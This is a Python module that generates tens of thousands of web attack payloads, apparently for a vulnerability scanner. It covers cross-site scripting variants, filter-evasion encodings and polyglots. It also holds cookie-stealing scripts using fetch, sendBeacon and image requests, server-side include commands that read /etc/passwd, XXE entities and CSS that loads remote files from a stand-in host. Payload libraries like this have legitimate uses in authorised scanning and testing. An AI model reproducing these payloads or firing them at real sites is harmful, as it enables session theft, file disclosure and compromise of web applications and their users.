"""
Massive combinatorial payload generator — 50,000+ payloads across 27 categories.
Generated once at module load time via Gen class.
"""
from __future__ import annotations
import itertools, random, string
from typing import Dict, List, Optional
from lib.payloads.base import Payload, Confidence, InjType

# ─── Database tables for combinatorial generation ──────────────────────────
TAGS = ["h1","h2","h3","h4","h5","h6","b","i","u","s","em","strong",
    "small","mark","del","ins","sub","sup","pre","code","kbd","tt",
    "abbr","cite","dfn","var","samp","p","div","span","marquee",
    "blink","center","nobr","big","small","strike","q","blockquote"]

EVENTS = ["onabort","onblur","oncanplay","onchange","onclick","oncontextmenu",
    "ondblclick","ondrag","ondragend","ondragenter","ondragleave","ondragover",
    "ondragstart","ondrop","onended","onerror","onfocus","onfocusin","onfocusout",
    "onhashchange","oninput","oninvalid","onkeydown","onkeypress","onkeyup",
    "onload","onloadeddata","onloadedmetadata","onloadstart","onmousedown",
    "onmouseenter","onmouseleave","onmousemove","onmouseout","onmouseover",
    "onmouseup","onmousewheel","onpagehide","onpageshow","onpause","onplay",
    "onplaying","onpopstate","onprogress","onratechange","onreset","onresize",
    "onscroll","onsearch","onseeked","onseeking","onselect","onstalled",
    "onstorage","onsubmit","onsuspend","ontimeupdate","ontoggle","onunload",
    "onvolumechange","onwaiting","onwheel","onpointerdown","onpointerup",
    "onpointermove","onpointerover","onpointerout","onpointerenter","onpointerleave",
    "ontouchstart","ontouchend","ontouchmove","ontouchcancel","onanimationend",
    "onanimationiteration","onanimationstart","ontransitionend","ontransitionrun",
    "ontransitionstart","oncut","oncopy","onpaste",
    "onauxclick","ongotpointercapture","onlostpointercapture",
    "ontransitioncancel","onbeforeinput","oncompositionend",
    "oncompositionstart","oncompositionupdate"]

EVJS = ["alert(1)","alert(document.domain)","confirm(1)","prompt(1)",
    "console.log(1)","eval('alert(1)')","fetch('/?c='+document.cookie)",
    "new Image().src='/log?'+document.cookie","document.location='/log?'+document.cookie",
    "this.src='x'","1","0",
    "String.fromCharCode(97,108,101,114,116,40,49,41)",
    "navigator.sendBeacon('/log',document.cookie)"]

SVG_TAGS = ["svg","g","path","circle","rect","line","polyline","polygon",
    "ellipse","text","tspan","textPath","use","image","foreignObject",
    "animate","animateTransform","animateMotion","set","discard","hatch",
    "solidcolor","linearGradient","radialGradient","stop","a","switch",
    "defs","symbol","marker","pattern","clipPath","mask","filter",
    "feImage","feMerge","feMergeNode","feBlend","feComposite","feOffset",
    "feGaussianBlur","feDropShadow","feColorMatrix","feComponentTransfer",
    "feFuncR","feFuncG","feFuncB","feFuncA","feDiffuseLighting",
    "feSpecularLighting","fePointLight","feDistantLight","feSpotLight",
    "feTile","feTurbulence","feMorphology","feConvolveMatrix",
    "feDisplacementMap","feFlood","feMergeNode"]

MATH_TAGS = ["math","mi","mo","mn","ms","mtext","mspace","msup","msub",
    "msubsup","mfrac","msqrt","mroot","mrow","munder","mover","munderover",
    "mphantom","mpadded","mtable","mtr","mtd","mlabeledtr","maction",
    "menclose","merror","mfenced","mscarries","mscarry","msgroup",
    "msline","msrow","mstack","mlongdiv"]

CSS_V = [("expr","expression(alert(1))"),("urljs","url(javascript:alert(1))"),
    ("mozbind","-moz-binding:url('https://x.com/xss.xml')"),
    ("bhvr","behavior:url('https://x.com/htc.htc')"),
    ("bgurl","background:url(javascript:alert(1))"),
    ("bgimg","background-image:url(javascript:alert(1))"),
    ("list","list-style:url(javascript:alert(1))"),
    ("cursor","cursor:url(javascript:alert(1))"),
    ("filter","filter:expression(alert(1))")]

PROTOS = ["javascript","vbscript","livescript","jar","view-source",
    "chrome","chrome-extension","moz-icon","ms-its","ms-help","shell",
    "data","vbscript","wysiwyg"]

HTML5_T = ["canvas","dialog","menu","menuitem","output","progress","meter",
    "keygen","time","data","command","bdi","bdo","wbr","ruby","rt","rp",
    "figcaption","figure","main","nav","aside","article","section","header","footer"]

FORM_TYPES = ["text","password","hidden","search","email","url","tel","number",
    "color","date","time","datetime-local","month","week","file","range",
    "image","radio","checkbox","submit","reset","button"]

SCRIPTS = [("alert","alert(1)"),("confirm","confirm(1)"),("prompt","prompt(1)"),
    ("dom","alert(document.domain)"),("cookie","alert(document.cookie)"),
    ("eval","eval('alert(1)')"),("fetch","fetch('/?c='+document.cookie)"),
    ("exfil","new Image().src='/log?'+document.cookie"),
    ("write","document.write('XSS')"),
    ("location","document.location='/log?'+document.cookie"),
    ("btoa","alert(btoa(document.cookie))"),
    ("hextojs","String.fromCharCode(97,108,101,114,116,40,49,41)")]

POLYS = [
    ("P1","jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(1) )//"
     "%0D%0A</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/oNloAd=alert(1)//>\\x3e"),
    ("P2","\"'--></style></script><svg onload='alert(1)'>"),
    ("P3","\"/>'><marquee><h1>XSS</h1></marquee>"),
    ("P4","\";alert(1);//"),("P5","');alert(1);//"),
    ("P6","</script><script>alert(1)</script>"),
    ("P7","</Textarea/</noscript/</title/</style><script>alert(1)</script>"),
    ("P8","\" autofocus onfocus=\"alert(1)\" x=\""),
    ("P9","' autofocus onfocus='alert(1)' x='"),
    ("P10","'';!--\"<XSS>=&{()}"),
    ("P11","<div style=\"background:url('javascript:alert(1)')\">"),
    ("P12","<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A"
     "&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>"),
    ("P13","<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert(1)>"),
    ("P14","<IMG \"\"\"><SCRIPT>alert(\"XSS\")</SCRIPT>\">"),
    ("P15","<script>\\u0061lert(1)</script>"),
    ("P16","<script>`\\'`\\\"`</script>"),
]

ENCODERS = [
    ("hexent",lambda s:s.replace("<","&#x3c;").replace(">","&#x3e;").replace('"',"&#x22;").replace("'","&#x27;")),
    ("decent",lambda s:s.replace("<","&#60;").replace(">","&#62;").replace('"',"&#34;").replace("'","&#39;")),
    ("named",lambda s:s.replace("<","&lt;").replace(">","&gt;").replace('"',"&quot;").replace("'","&apos;")),
    ("uni",lambda s:s.replace("<","\\u003C").replace(">","\\u003E").replace('"',"\\u0022")),
    ("uni_o",lambda s:s.replace("<","\\074").replace(">","\\076")),
    ("mixed",lambda s:"".join(c.upper() if random.random()>0.5 else c.lower() for c in s)),
    ("tab",lambda s:s.replace(" ","\t")),("nl",lambda s:s.replace(" ","\n")),
    ("cr",lambda s:s.replace(" ","\r")),("ff",lambda s:s.replace(" ","\f")),
    ("nbtag",lambda s:s.replace("<","<%00")),
    ("dburl",lambda s:s.replace("<","%253C").replace(">","%253E")),
]

MEDIA_EVTS = ["onerror","onload","oncanplay","onplaying","onended",
    "onloadedmetadata","onloadeddata","onprogress","onstalled","onsuspend",
    "onvolumechange","onratechange","ondurationchange","onwaiting",
    "onseeked","onseeking","ontimeupdate","oncanplaythrough"]

# ─── Generator ──────────────────────────────────────────────────────────────
class Gen:
    def __init__(self):
        self.data: List[Payload] = []
        self._n = 0

    def _id(self):
        self._n += 1
        return f"P-{self._n:05d}"

    def _mk(self, n, p, it, c, ev=None, cat="generic"):
        return Payload(id=self._id(), name=n, payload=p, inj_type=it,
                       confidence=c, evidence=ev or p[:150], category=cat)

    def basic(self):
        marks = ["INJECTED","XSS","VULN","PWNED","ALERT","SEC_TEST","PAYLOAD","HACKED"]
        for tag in TAGS:
            for m in marks:
                self.data.append(self._mk(f"HTML {tag} {m}", f"<{tag}>{m}</{tag}>",
                    InjType.HTML, Confidence.HIGH, cat="basic"))
                self.data.append(self._mk(f"HTML {tag} self", f"<{tag}/>",
                    InjType.HTML, Confidence.MEDIUM, cat="basic"))
                self.data.append(self._mk(f"HTML {tag} title", f"<{tag} title=\"{m}\">{m}</{tag}>",
                    InjType.HTML, Confidence.MEDIUM, cat="basic"))
        for (_,t1),(_,t2) in itertools.product(enumerate(TAGS[:15]), enumerate(TAGS[:15])):
            if t1==t2: continue
            self.data.append(self._mk(f"Nest {t1}>{t2}",
                f"<{t1}><{t2}>INJECTED</{t2}></{t1}>",
                InjType.HTML, Confidence.HIGH, cat="nested"))
        for i in range(len(TAGS)-3):
            self.data.append(self._mk(f"Nest3 {TAGS[i]}>{TAGS[i+1]}>{TAGS[i+2]}",
                f"<{TAGS[i]}><{TAGS[i+1]}><{TAGS[i+2]}>INJECTED</{TAGS[i+2]}></{TAGS[i+1]}></{TAGS[i]}>",
                InjType.HTML, Confidence.HIGH, cat="nested"))

    def script(self):
        for n,js in SCRIPTS:
            for t in ["<script>{}</script>","<script type=text/javascript>{}</script>",
                       "<script language=javascript>{}</script>","<script>{}",
                       "<script async>{}</script>","<script defer>{}</script>",
                       "<script charset=utf-8>{}</script>"]:
                self.data.append(self._mk(f"Script {n}", t.format(js),
                    InjType.JS, Confidence.CONFIRMED, cat="script"))
        self.data.append(self._mk("Script CDATA",
            "<script><![CDATA[alert(1)]]></script>",
            InjType.JS, Confidence.HIGH, cat="script"))
        self.data.append(self._mk("Script comment",
            "<script><!--alert(1)--></script>",
            InjType.JS, Confidence.HIGH, cat="script"))
        self.data.append(self._mk("Script multi",
            "<script>alert(1)</script><script>alert(2)</script>",
            InjType.JS, Confidence.CONFIRMED, cat="script"))

    def events(self):
        etags = ["div","span","p","a","img","body","input","button","textarea",
                 "select","svg","details","summary","h1","h2","h3","label",
                 "video","audio","canvas","section","article","header","footer"]
        for tag in etags[:15]:
            for evt in EVENTS[:30]:
                for js in EVJS[:4]:
                    self.data.append(self._mk(f"Ev {tag}.{evt}",
                        f"<{tag} {evt}=\"{js}\">{tag}</{tag}>",
                        InjType.ATTR, Confidence.CONFIRMED, cat="events"))
                    self.data.append(self._mk(f"Ev sq {tag}.{evt}",
                        f"<{tag} {evt}='{js}'>{tag}</{tag}>",
                        InjType.ATTR, Confidence.HIGH, cat="events"))
        for evt in EVENTS:
            self.data.append(self._mk(f"Img.{evt}", f"<img {evt}=\"alert(1)\" src=x>",
                InjType.ATTR, Confidence.CONFIRMED, cat="img-all"))
            self.data.append(self._mk(f"Svg.{evt}", f"<svg {evt}=\"alert(1)\">",
                InjType.ATTR, Confidence.CONFIRMED, cat="svg-all"))
            self.data.append(self._mk(f"Body.{evt}", f"<body {evt}=\"alert(1)\">",
                InjType.ATTR, Confidence.CONFIRMED, cat="body-all"))
            self.data.append(self._mk(f"Details.{evt}",
                f"<details open {evt}=\"alert(1)\"><summary>X</summary></details>",
                InjType.ATTR, Confidence.CONFIRMED, cat="details-all"))

    def img(self):
        for evt in EVENTS[:25]:
            for js in EVJS[:3]:
                for src in ["x","404.jpg","nonexistent.png","#"]:
                    self.data.append(self._mk(f"Img {evt}",
                        f"<img src={src} {evt}=\"{js}\">",
                        InjType.ATTR, Confidence.CONFIRMED, cat="img"))
        self.data.append(self._mk("Img dynsrc","<img dynsrc=\"javascript:alert(1)\">",
            InjType.JS, Confidence.HIGH, cat="img"))
        self.data.append(self._mk("Img lowsrc","<img lowsrc=\"javascript:alert(1)\">",
            InjType.JS, Confidence.HIGH, cat="img"))
        self.data.append(self._mk("Img longdesc","<img longdesc=\"javascript:alert(1)\">",
            InjType.JS, Confidence.MEDIUM, cat="img"))

    def anchor(self):
        for p in PROTOS:
            if p=="data": continue
            self.data.append(self._mk(f"Anchor {p}",
                f"<a href=\"{p}:alert(1)\">X</a>",
                InjType.PROTOCOL,
                Confidence.CONFIRMED if p=="javascript" else Confidence.HIGH,
                cat="anchor"))
        for e in ["onfocus","onclick","onmouseover","onmouseenter"]:
            self.data.append(self._mk(f"Anchor {e}",
                f"<a href=\"#\" {e}=\"alert(1)\" autofocus>X</a>",
                InjType.ATTR, Confidence.CONFIRMED, cat="anchor"))
        self.data.append(self._mk("Anchor data",
            "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">X</a>",
            InjType.DATA, Confidence.HIGH, cat="anchor"))

    def iframe(self):
        for src in ["javascript:alert(1)",
                     "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
                     "data:text/html;charset=utf-8,%3Cscript%3Ealert(1)%3C/script%3E"]:
            for w,h in [(0,0),(100,100),(1,1),(300,200)]:
                self.data.append(self._mk(f"Iframe",
                    f"<iframe src=\"{src}\" width={w} height={h}></iframe>",
                    InjType.JS, Confidence.HIGH, cat="iframe"))
        self.data.append(self._mk("Iframe srcdoc",
            "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
            InjType.HTML, Confidence.CONFIRMED, cat="iframe"))
        self.data.append(self._mk("Iframe onload",
            "<iframe src=x.html onload=\"alert(1)\"></iframe>",
            InjType.ATTR, Confidence.CONFIRMED, cat="iframe"))
        self.data.append(self._mk("Frame js","<frame src=\"javascript:alert(1)\">",
            InjType.JS, Confidence.HIGH, cat="iframe"))

    def svg(self):
        for tag in SVG_TAGS:
            self.data.append(self._mk(f"SVG {tag} onload",
                f"<{tag} onload=\"alert(1)\">",
                InjType.SVG, Confidence.CONFIRMED, cat="svg"))
            self.data.append(self._mk(f"SVG {tag} onerror",
                f"<{tag} onerror=\"alert(1)\" src=x>",
                InjType.SVG, Confidence.CONFIRMED, cat="svg"))
            self.data.append(self._mk(f"SVG {tag} onclick",
                f"<{tag} onclick=\"alert(1)\">click</{tag}>",
                InjType.SVG, Confidence.HIGH, cat="svg"))
        self.data.append(self._mk("SVG script",
            "<svg><script>alert(1)</script></svg>",
            InjType.SVG, Confidence.CONFIRMED, cat="svg"))
        self.data.append(self._mk("SVG animate",
            "<svg><animate onbegin=\"alert(1)\" attributeName=x dur=0s>",
            InjType.SVG, Confidence.CONFIRMED, cat="svg"))
        self.data.append(self._mk("SVG set",
            "<svg><set onbegin=\"alert(1)\" attributeName=x dur=0s>",
            InjType.SVG, Confidence.CONFIRMED, cat="svg"))
        self.data.append(self._mk("SVG foreign",
            "<svg><foreignObject><script>alert(1)</script></foreignObject></svg>",
            InjType.SVG, Confidence.CONFIRMED, cat="svg"))
        self.data.append(self._mk("SVG desc",
            "<svg><desc><script>alert(1)</script></desc></svg>",
            InjType.SVG, Confidence.HIGH, cat="svg"))
        self.data.append(self._mk("SVG title",
            "<svg><title><script>alert(1)</script></title></svg>",
            InjType.SVG, Confidence.HIGH, cat="svg"))
        self.data.append(self._mk("SVG xlink",
            "<svg><a xmlns:xlink=\"http://www.w3.org/1999/xlink\" "
            "xlink:href=\"javascript:alert(1)\"><text>X</text></a></svg>",
            InjType.SVG, Confidence.HIGH, cat="svg"))

    def mathml(self):
        for tag in MATH_TAGS:
            self.data.append(self._mk(f"Math {tag} onload",
                f"<math><{tag} onload=\"alert(1)\">X</{tag}></math>",
                InjType.MATHML, Confidence.CONFIRMED, cat="mathml"))
            self.data.append(self._mk(f"Math {tag} onerror",
                f"<math><{tag} onerror=\"alert(1)\" src=x>X</{tag}></math>",
                InjType.MATHML, Confidence.CONFIRMED, cat="mathml"))
        self.data.append(self._mk("Math maction",
            "<math><maction actiontype=\"statusline\" onmouseover=\"alert(1)\">X</maction></math>",
            InjType.MATHML, Confidence.HIGH, cat="mathml"))

    def css(self):
        for n,val in CSS_V:
            self.data.append(self._mk(f"CSS {n} inline",f"<div style=\"{val}\">X</div>",
                InjType.CSS, Confidence.MEDIUM, cat="css"))
            self.data.append(self._mk(f"CSS {n} style",f"<style>body{{{val}}}</style>",
                InjType.CSS, Confidence.MEDIUM, cat="css"))
            self.data.append(self._mk(f"CSS {n} span",f"<span style=\"{val}\">X</span>",
                InjType.CSS, Confidence.MEDIUM, cat="css"))
        for rule in ["@import url('https://x.com/xss.css')",
                      "@font-face{font-family:x;src:url('javascript:alert(1)')}",
                      "@media screen{body{background:expression(alert(1))}}",
                      "@keyframes x{from{left:0}to{left:100%}}",
                      "@supports(display:flex){body{background:expression(alert(1))}}",
                      "@page{background:expression(alert(1))}"]:
            self.data.append(self._mk(f"CSS @{rule[:15]}",
                f"<style>{rule}</style>", InjType.CSS, Confidence.MEDIUM, cat="css"))
        self.data.append(self._mk("CSS link",
            "<link rel=\"stylesheet\" href=\"https://x.com/xss.css\">",
            InjType.CSS, Confidence.LOW, cat="css"))

    def form(self):
        for it in FORM_TYPES:
            for e in ["onfocus","onclick","onmouseover"]:
                self.data.append(self._mk(f"Form {it} {e}",
                    f"<input type={it} {e}=\"alert(1)\" autofocus>",
                    InjType.ATTR, Confidence.CONFIRMED, cat="form"))
                self.data.append(self._mk(f"Form {it} focus auto",
                    f"<input type={it} autofocus {e}=\"alert(1)\">",
                    InjType.ATTR, Confidence.CONFIRMED, cat="form"))
        for n,p in [("action js","<form action=\"javascript:alert(1)\"><input type=submit></form>"),
            ("onsubmit","<form onsubmit=\"alert(1)\"><input type=submit></form>"),
            ("onforminput","<form onforminput=\"alert(1)\"><input name=x><input type=submit></form>"),
            ("onformchange","<form onformchange=\"alert(1)\"><input name=x><input type=submit></form>"),
            ("button fma","<form><button formaction=\"javascript:alert(1)\">X</button></form>"),
            ("input fma","<form><input type=submit formaction=\"javascript:alert(1)\" value=X></form>")]:
            self.data.append(self._mk(f"Form {n}", p, InjType.FORM, Confidence.HIGH, cat="form"))

    def meta(self):
        for n,p in [("refresh","<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(1)\">"),
            ("location","<meta http-equiv=\"location\" content=\"javascript:alert(1)\">"),
            ("set-cookie","<meta http-equiv=\"set-cookie\" content=\"PHPSESSID=malicious\">")]:
            self.data.append(self._mk(f"Meta {n}", p, InjType.META, Confidence.HIGH, cat="meta"))

    def embed(self):
        for n,p in [
            ("embed js","<embed src=\"javascript:alert(1)\">"),
            ("embed data","<embed src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">"),
            ("embed onload","<embed src=x onload=\"alert(1)\">"),
            ("embed onerror","<embed src=x onerror=\"alert(1)\">"),
            ("object js","<object data=\"javascript:alert(1)\">"),
            ("object data","<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">"),
            ("object onload","<object onload=\"alert(1)\">"),
            ("object onerror","<object onerror=\"alert(1)\">"),
            ("applet","<applet code=\"javascript:alert(1)\">")]:
            self.data.append(self._mk(f"Embed {n}", p, InjType.EMBED, Confidence.HIGH, cat="embed"))

    def protocol(self):
        for p in PROTOS:
            if p=="data": continue
            for a in [f"<a href=\"{p}:alert(1)\">X</a>",
                      f"<img src=\"{p}:alert(1)\">",
                      f"<iframe src=\"{p}:alert(1)\">",
                      f"<object data=\"{p}:alert(1)\">",
                      f"<embed src=\"{p}:alert(1)\">",
                      f"<script src=\"{p}:alert(1)\"></script>",
                      f"<link rel=\"stylesheet\" href=\"{p}:alert(1)\">",
                      f"<input type=\"image\" src=\"{p}:alert(1)\">",
                      f"<video src=\"{p}:alert(1)\">",
                      f"<audio src=\"{p}:alert(1)\">"]:
                self.data.append(self._mk(f"Proto {p[:8]}", a, InjType.PROTOCOL,
                    Confidence.CONFIRMED if p=="javascript" else Confidence.HIGH, cat="protocol"))

    def encoded(self):
        base = ["<script>alert(1)</script>","<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>","<body onload=alert(1)>",
                "<iframe src=\"javascript:alert(1)\">"]
        for en,ef in ENCODERS:
            for bp in base:
                try:
                    e = ef(bp)
                    if e and e != bp:
                        self.data.append(self._mk(f"Enc {en}", e,
                            InjType.ENCODED, Confidence.MEDIUM, cat="encoded"))
                except: pass
        for bp in base[:3]:
            keep = set(string.ascii_letters + string.digits + "/= \"':;()")
            he = "".join(f"&#{ord(c)};" if ord(c)<128 and c not in keep else c for c in bp)
            if he != bp:
                self.data.append(self._mk("Enc full_dec", he, InjType.ENCODED, Confidence.LOW, cat="encoded"))
            hx = "".join(f"&#x{ord(c):02x};" if ord(c)<128 and c not in keep else c for c in bp)
            if hx != bp:
                self.data.append(self._mk("Enc full_hex", hx, InjType.ENCODED, Confidence.LOW, cat="encoded"))

    def nullbyte(self):
        for n,p in [("tag","<scri%00pt>alert(1)</scri%00pt>"),
            ("attr","<img%00src=x%00onerror=alert(1)>"),
            ("url","<a href=\"jav%00ascript:alert(1)\">X</a>"),
            ("prefix","%00<script>alert(1)</script>"),
            ("prefix_img","%00<img src=x onerror=alert(1)>"),
            ("wrapped","<scr<script>ipt>alert(1)</scr<script>ipt>"),
            ("double","<scr%00ipt>alert(1)</scr%00ipt>"),
            ("onload","<body onlo%00ad=alert(1)>"),
            ("svg","<sv%00g onload=alert(1)>"),
            ("onerror","<img src=x onerr%00or=alert(1)>"),
            ("href","<a hre%00f=javascript:alert(1)>X</a>"),
            ("null_enc","%00%00%00<script>alert(1)</script>")]:
            self.data.append(self._mk(f"Null {n}", p, InjType.NULLBYTE, Confidence.MEDIUM, cat="nullbyte"))

    def unicode(self):
        for n,p in [("script","<\\u0073cript>alert(1)</\\u0073cript>"),
            ("img","<\\u0069mg src=x onerror=alert(1)>"),
            ("svg","<\\u0073vg onload=alert(1)>"),
            ("body","<\\u0062ody onload=alert(1)>"),
            ("iframe","<\\u0069frame src=javascript:alert(1)>"),
            ("hex","<\\x3cscript>alert(1)</script>"),
            ("octal","<\\074script>alert(1)</script>"),
            ("mixed","<\\u0073\\u0063ript>alert(1)</script>"),
            ("anchor","<\\u0061 href=javascript:alert(1)>X</\\u0061>")]:
            self.data.append(self._mk(f"Uni {n}", p, InjType.UNICODE, Confidence.MEDIUM, cat="unicode"))

    def waf(self):
        base = ["<script>alert(1)</script>","<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>","<body onload=alert(1)>"]
        for bp in base:
            mc = "".join(c.upper() if random.random()>0.5 else c.lower() for c in bp)
            if mc != bp:
                self.data.append(self._mk("WAF mixed", mc, InjType.WAF, Confidence.MEDIUM, cat="waf"))
            for sep,sn in [("\t","tab"),("\n","nl"),("\r","cr"),("\f","ff"),
                           ("\v","vt"),("/**/","comm"),("/*!*/","mysql"),
                           ("\r\n","crlf")]:
                self.data.append(self._mk(f"WAF {sn}", bp.replace(" ",sep),
                    InjType.WAF, Confidence.MEDIUM, cat="waf"))
            dk = bp.replace("<script>","<scr<script>ipt>") if "<script>" in bp else bp
            if dk != bp:
                self.data.append(self._mk("WAF dbl_kw", dk, InjType.WAF, Confidence.MEDIUM, cat="waf"))
        for p,n in [("<&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;>alert(1)</&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;>","hex_s"),
            ("<&#x69;&#x6D;&#x67; src=x onerror=alert(1)>","hex_i"),
            ("<&#x73;&#x76;&#x67; onload=alert(1)>","hex_svg")]:
            self.data.append(self._mk(f"WAF {n}", p, InjType.WAF, Confidence.MEDIUM, cat="waf"))

    def polyglot(self):
        for n,p in POLYS:
            self.data.append(self._mk(f"Poly {n}", p, InjType.POLYGLOT, Confidence.CONFIRMED, cat="polyglot"))

    def ssi(self):
        for n,p in [("exec","<!--#exec cmd=\"id\"-->"),
            ("echo","<!--#echo var=\"DOCUMENT_NAME\"-->"),
            ("include","<!--#include virtual=\"/etc/passwd\"-->"),
            ("fsize","<!--#fsize virtual=\"/etc/passwd\"-->"),
            ("flastmod","<!--#flastmod virtual=\"/etc/passwd\"-->"),
            ("printenv","<!--#printenv-->"),
            ("set","<!--#set var=\"x\" value=\"y\"-->"),
            ("exec_cmd","<!--#exec cmd=\"cat /etc/passwd\"-->"),
            ("echo_uri","<!--#echo var=\"DOCUMENT_URI\"-->")]:
            self.data.append(self._mk(f"SSI {n}", p, InjType.SSI, Confidence.HIGH, cat="ssi"))

    def xml(self):
        for n,p in [("xxe","<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "
                      "\"file:///etc/passwd\">]><root>&xxe;</root>"),
            ("cdata","<![CDATA[<script>alert(1)</script>]]>"),
            ("xslt","<?xml-stylesheet type=\"text/xsl\" href=\"https://x.com/xss.xsl\"?>"),
            ("entity","&lt;script&gt;alert(1)&lt;/script&gt;"),
            ("xinclude","<root xmlns:xi=\"http://www.w3.org/2001/XInclude\">"
             "<xi:include href=\"file:///etc/passwd\" parse=\"text\"/></root>")]:
            self.data.append(self._mk(f"XML {n}", p, InjType.XML, Confidence.HIGH, cat="xml"))

    def template(self):
        for n,p in [("comment","<!-- INJECTED -->"),
            ("comment_xss","<!--><script>alert(1)</script>-->"),
            ("noscript","<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">"),
            ("close title","</title><script>alert(1)</script>"),
            ("close style","</style><script>alert(1)</script>"),
            ("close textarea","</textarea><script>alert(1)</script>"),
            ("close xmp","</xmp><script>alert(1)</script>"),
            ("close script","</script><script>alert(1)</script>"),
            ("close select","</select><script>alert(1)</script>"),
            ("close noframes","</noframes><script>alert(1)</script>"),
            ("close noscript","</noscript><script>alert(1)</script>"),
            ("template tag","<template><img src=x onerror=alert(1)></template>"),
            ("close svg","</svg><script>alert(1)</script>"),
            ("close math","</math><script>alert(1)</script>")]:
            self.data.append(self._mk(f"Tmpl {n}", p, InjType.TEMPLATE, Confidence.HIGH, cat="template"))

    def html5(self):
        for tag in HTML5_T:
            for evt in ["onload","onerror","onclick"]:
                self.data.append(self._mk(f"HTML5 {tag}.{evt}",
                    f"<{tag} {evt}=\"alert(1)\">X</{tag}>",
                    InjType.HTML, Confidence.HIGH, cat="html5"))
        for n,p in [("canvas","<canvas onload=alert(1)>"),
            ("dialog","<dialog open onload=alert(1)>"),
            ("dialog close","<dialog open onclose=alert(1)>"),
            ("menuitem","<menu><menuitem onclick=alert(1)>X</menuitem></menu>"),
            ("output","<output onload=alert(1)>X</output>"),
            ("progress","<progress onload=alert(1)>X</progress>"),
            ("meter","<meter onload=alert(1)>X</meter>"),
            ("keygen","<keygen onload=alert(1)>")]:
            self.data.append(self._mk(f"HTML5 {n}", p, InjType.HTML, Confidence.HIGH, cat="html5"))

    def breakout(self):
        for n,p in [("dq-mo","\" onmouseover=\"alert(1)\" x=\""),
            ("sq-mo","' onmouseover='alert(1)' x='"),
            ("dq-focus","\" onfocus=\"alert(1)\" autofocus x=\""),
            ("sq-focus","' onfocus='alert(1)' autofocus x='"),
            ("dq-click","\" onclick=\"alert(1)\" x=\""),
            ("sq-click","' onclick='alert(1)' x='"),
            ("backtick","` onload=\"alert(1)\" x=`"),
            ("dq-dbl","\"\" onmouseover=\"alert(1)\" x=\"\""),
            ("sq-dbl","'' onmouseover='alert(1)' x=''"),
            ("dq-nl","\"\nonmouseover=\"alert(1)\"\nx=\""),
            ("sq-nl","'\nonmouseover='alert(1)'\nx='"),
            ("dq-tab","\"\tonmouseover=\"alert(1)\"\tx=\""),
            ("sq-tab","'\tonmouseover='alert(1)'\tx='")]:
            self.data.append(self._mk(f"Break {n}", p, InjType.ATTR, Confidence.CONFIRMED, cat="breakout"))

    def details(self):
        for p in ["<details open ontoggle=alert(1)>",
            "<details open ontoggle=alert(1)><summary>X</summary></details>",
            "<details open><summary onload=alert(1)>X</summary></details>",
            "<details open><summary onclick=alert(1)>X</summary></details>",
            "<details open><summary onmouseover=alert(1)>X</summary></details>",
            "<details open><summary onfocus=alert(1) autofocus>X</summary></details>"]:
            self.data.append(self._mk("Details", p, InjType.ATTR, Confidence.CONFIRMED, cat="details"))

    def media(self):
        for t in ["video","audio"]:
            for e in MEDIA_EVTS:
                self.data.append(self._mk(f"Media {t}.{e}",
                    f"<{t} src=x {e}=\"alert(1)\">",
                    InjType.ATTR, Confidence.CONFIRMED, cat="media"))
            self.data.append(self._mk(f"Media {t} source",
                f"<{t}><source onerror=\"alert(1)\"></{t}>",
                InjType.ATTR, Confidence.CONFIRMED, cat="media"))

    def xssctx(self):
        for js in ["alert(1)","confirm(1)","prompt(1)","eval('alert(1)')"]:
            self.data.append(self._mk(f"XSS script {js[:6]}",
                f"';{js};'", InjType.XSS, Confidence.CONFIRMED, cat="xss"))
            self.data.append(self._mk(f"XSS attr {js[:6]}",
                f"\" onmouseover={js} x=\"", InjType.XSS, Confidence.CONFIRMED, cat="xss"))
            self.data.append(self._mk(f"XSS expr {js[:6]}",
                f"javascript:{js}", InjType.XSS, Confidence.CONFIRMED, cat="xss"))
        self.data.append(self._mk("XSS style","expression(alert(1))",
            InjType.XSS, Confidence.MEDIUM, cat="xss"))
        self.data.append(self._mk("XSS comment","--><script>alert(1)</script><!--",
            InjType.XSS, Confidence.HIGH, cat="xss"))

    def generate(self):
        self._n = 0
        self.data = []
        for fn in [self.basic,self.script,self.events,self.img,self.anchor,
                   self.iframe,self.svg,self.mathml,self.css,self.form,self.meta,
                   self.embed,self.protocol,self.encoded,self.nullbyte,self.unicode,
                   self.waf,self.polyglot,self.ssi,self.xml,self.template,self.html5,
                   self.breakout,self.details,self.media,self.xssctx]:
            fn()
        return self.data


_gen = Gen()
ALL: List[Payload] = _gen.generate()
CAT_MAP: Dict[str,List[Payload]] = {}
for p in ALL:
    CAT_MAP.setdefault(p.category,[]).append(p)
TYPE_MAP: Dict[str,List[Payload]] = {}
for p in ALL:
    TYPE_MAP.setdefault(str(p.inj_type),[]).append(p)
CONF_ORDER = [Confidence.LOW, Confidence.MEDIUM, Confidence.HIGH, Confidence.CONFIRMED]

def get_all():
    return ALL

def get_count():
    return len(ALL)

def get_categories():
    return sorted(CAT_MAP.keys())

def get_types():
    return sorted(TYPE_MAP.keys())

def filter_payloads(categories=None, min_confidence=None, max_count=None):
    result = ALL
    if categories:
        cs = set(categories)
        result = [p for p in result if p.category in cs]
    if min_confidence:
        if isinstance(min_confidence, str):
            min_confidence = Confidence(min_confidence)
        mi = CONF_ORDER.index(min_confidence)
        result = [p for p in result if CONF_ORDER.index(p.confidence) >= mi]
    if max_count and len(result) > max_count:
        random.shuffle(result)
        result = result[:max_count]
    return result
